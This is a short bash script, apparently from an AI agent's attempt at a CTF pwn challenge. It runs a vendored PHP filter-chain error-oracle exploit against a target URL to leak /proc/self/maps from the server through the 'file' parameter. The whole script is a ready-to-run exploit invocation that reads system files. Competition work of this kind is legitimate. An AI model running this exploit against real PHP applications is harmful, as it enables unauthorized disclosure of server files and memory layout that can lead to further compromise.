#!/usr/bin/env bash
set -euo pipefail

CHAL="/Users/jeromequeck/CTF/competitions/r3ctf-2026/challenges/Pwn/definitely-not-a-web-chal"
ATTEMPT="$CHAL/solve/attempt-codex-02"
PREV="$CHAL/solve/attempt-codex-01"
TARGET="$(cat "$ATTEMPT/target_url.txt")"

cd "$CHAL"
export PYTHONPATH="$PREV/vendor:$PREV/vendor/php_filter_chains_oracle_exploit"

/Users/jeromequeck/CTF/.venv/bin/python \
  "$PREV/vendor/php_filter_chains_oracle_exploit/filters_chain_oracle_exploit.py" \
  --target "$TARGET" \
  --file "/proc/self/maps" \
  --parameter file \
  --data '{"submit":"{}","key":"x"}' \
  --match "Allowed memory size of" \
  --log "$ATTEMPT/leak_proc_self_maps.log"
